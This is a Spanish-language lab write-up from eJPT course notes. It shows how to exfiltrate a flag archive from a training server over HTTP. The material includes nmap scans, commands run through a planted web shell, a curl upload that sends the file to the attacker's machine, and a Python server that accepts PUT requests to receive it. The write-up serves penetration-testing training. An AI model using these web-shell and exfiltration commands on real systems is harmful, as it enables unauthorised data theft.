---
title: "Exfiltración de Datos"
aliases:
  - "Data Exfiltration"
  - "eJPT - Exfiltración de Datos"
course: eJPT
module: "Laboratorios de Prerrequisitos PTSv1"
type: lab
tags:
  - ine/ejpt/prerequisites
  - ine/ejpt/exfiltration
  - ine/ejpt/labs
  - tipo/lab
lang: es
---

# 🔬 Exfiltración de Datos

> **Navegación:** [Inicio](../../../README.md) › [eJPT](../../README.md) › [Preparación para el Examen - Laboratorios](../README.md) › [Laboratorios de Prerrequisitos PTSv1](README.md) › Exfiltración de Datos

La instancia con interfaz gráfica de Kali OS está alojada en la web de INE, donde:

* Has explotado un endpoint de API vulnerable y lo has sobrescrito con código malicioso. Esta modificación te permite ejecutar comandos en el servidor que aloja la API como un _usuario sin privilegios_ (es decir, `student`). Hay un archivo confidencial con la flag dentro de un archivo comprimido `.zip` en el _directorio home del usuario student_.
* Existe un proceso de monitorización en el servidor que bloquea la mayoría de los protocolos _excepto el protocolo HTTP_ (cuando se usa el puerto **80**).
* El endpoint de la API es accesible en el dominio `demo.ine.local`.

_Objetivo_: Transferir el archivo comprimido `.zip` a tu máquina Kali mediante el protocolo HTTP y recuperar la flag.

_**Herramientas**_ utilizadas:

* **`nmap`**, **`curl`**
* Un navegador web
* Scripting en Python

## Solución

* Comprueba la dirección IP de la instancia de Kali y haz ping al servidor vulnerable.


```bash
ip -br -c a
ping demo.ine.local
```

```shell
root@INE:~# ip -br -c a
eth1@if126466    UP             192.70.33.2/24 
lo               UNKNOWN        127.0.0.1/8 
ip_vti0@NONE     DOWN           
eth0@if126463    UP             10.1.0.17/16

root@INE:~# ping demo.ine.local
PING demo.ine.local (192.70.33.3) 56(84) bytes of data.
64 bytes from demo.ine.local (192.70.33.3): icmp_seq=1 ttl=64 time=0.159 ms
```

* La dirección IP del servidor web es `192.70.33.3`

### nmap

* Realiza un escaneo con `nmap` para comprobar los puertos abiertos en el servidor:

  * _Escaneo simple_:

```bash
sudo nmap demo.ine.local
```

```bash
root@INE:~# sudo nmap demo.ine.local
Starting Nmap 7.92 ( https://nmap.org ) at 2022-05-05 15:34 IST
Nmap scan report for demo.ine.local (192.70.33.3)
Host is up (0.0000080s latency).
Not shown: 999 closed tcp ports (reset)
PORT     STATE SERVICE
8000/tcp open  http-alt
MAC Address: 02:42:C0:46:21:03 (Unknown)

Nmap done: 1 IP address (1 host up) scanned in 0.29 seconds
```

* _Escaneo avanzado_:

```bash
sudo nmap -sC -sV -oA nmap/dataexfiltration 192.70.33.3
```

**`-sC`** - para scripts predeterminados
**`-sV`** - sondea los puertos abiertos para determinar información de servicios y versiones
**`-oA`** - guarda la salida en los 3 formatos principales dentro de un directorio

```shell
root@INE:~# less nmap/dataexfiltration.nmap

# Nmap 7.92 scan initiated Thu May  5 14:31:09 2022 as: nmap -sC -sV -oA nmap/dataexfiltration 192.70.33.3
Nmap scan report for demo.ine.local (192.70.33.3)
Host is up (0.0000080s latency).
Not shown: 999 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
8000/tcp open  http    Werkzeug httpd 0.15.2 (Python 2.7.16)
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
MAC Address: 02:42:C0:46:21:03 (Unknown)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Thu May  5 14:31:15 2022 -- 1 IP address (1 host up) scanned in 6.91 seconds
```

- Hay un servidor web Python 2 (Werkzeug) ejecutándose en el puerto abierto **8000**.
- Comprueba la respuesta desde un navegador visitando `http://demo.ine.local:8000/`

![](assets/image-20220505111539250.png)

### Comandos en la Web Shell

* Pasa un parámetro llamado `cmd` en la URL mediante `?cmd=VALUE`:
  * **`http://demo.ine.local:8000/?cmd=pwd`**

![](assets/image-20220505120650948.png)

* **`http://demo.ine.local:8000/?cmd=ls+-l`** - comprueba el contenido del directorio actual (`pwd`):

![](assets/image-20220505120905753.png)

* El archivo _flag.zip_ debe transferirse a la instancia de Kali.
* Comprueba si el comando `curl` está disponible en el servidor:
  * **`http://demo.ine.local:8000/?cmd=curl+-h`** - `curl` está presente:

![](assets/image-20220505121232523.png)

* Se puede usar `curl` para exfiltrar el archivo `flag.zip` enviándolo mediante el protocolo HTTP a un servidor HTTP local en la instancia de Kali con la opción **`-T`**:

> [!note] Documentación de `curl` (`-T, --upload-file`)
> `-T, --upload-file`: Transfiere el archivo local especificado a la URL remota. Si no hay un nombre de archivo en la URL indicada, `curl` añadirá el nombre del archivo local. Ten en cuenta que debes usar una barra final `/` en el último directorio para indicar a `curl` que no hay nombre de archivo; de lo contrario, interpretará que el nombre del último directorio es el nombre del archivo remoto, lo que probablemente hará que la subida falle. Cuando se usa sobre un servidor HTTP(S), se emplea el método `PUT`.

### Servidor HTTP en Python

* Inicia un servidor HTTP en la máquina local con Python:

```bash
python -m SimpleHTTPServer 80
```


  * La IP de la instancia de Kali es `192.70.33.2`
  * `http://demo.ine.local:8000/?cmd=curl+192.70.33.2+-T+flag.zip`
  * _Respuesta de error: `Unsupported method ('PUT')`_

![](assets/image-20220505125425734.png)

* (Ocurre el mismo error con **`python3 -m http.server 80`**)
* Crea un script en Python para ejecutar un _servidor HTTP con soporte para PUT_.

```shell
root@INE:~# which python
/usr/bin/python

root@INE:~# nano httpserver.py
```

- Añade el siguiente código al script `httpserver.py`:

```python
#!/usr/bin/python
import SimpleHTTPServer
import BaseHTTPServer

class SputHTTPRequestHandler(SimpleHTTPServer.SimpleHTTPRequestHandler):
    def do_PUT(self):
        print self.headers
        length = int(self.headers["Content-Length"])
        path = self.translate_path(self.path)
        with open(path, "wb") as dst:
            dst.write(self.rfile.read(length))

if __name__ == '__main__':
    SimpleHTTPServer.test(HandlerClass=SputHTTPRequestHandler)
```

> [!quote] Crédito
> _Agradecimientos a_ [_BigBlueHat_](https://gist.github.com/BigBlueHat/0ca3894f715aac2f2e40af3a8aa0a436) _por el script._

* Ejecuta el servidor SimpleHTTP usando el script:

```bash
python httpserver.py 80
```

* Intenta de nuevo la petición `PUT` `http://demo.ine.local:8000/?cmd=curl+192.70.33.2+-T+flag.zip`
  * El archivo `flag.zip` fue recibido por el servidor.

![](assets/image-20220505130449931.png)

* Detén el servidor HTTP en ejecución y comprueba la carpeta para verificar el archivo descargado.

```bash
ls -l
```

![](assets/image-20220505131132654.png)

* Descomprime el archivo y recupera la flag:

```bash
unzip flag.zip
cat flag/flag.txt
```

![](assets/image-20220505131635395.png)

> [!success] ¡Laboratorio resuelto!

> [!tip] Recursos adicionales
> Consulta [An Introduction to Web Shells - by Acunetix](https://www.acunetix.com/blog/articles/introduction-web-shells-part-1/)
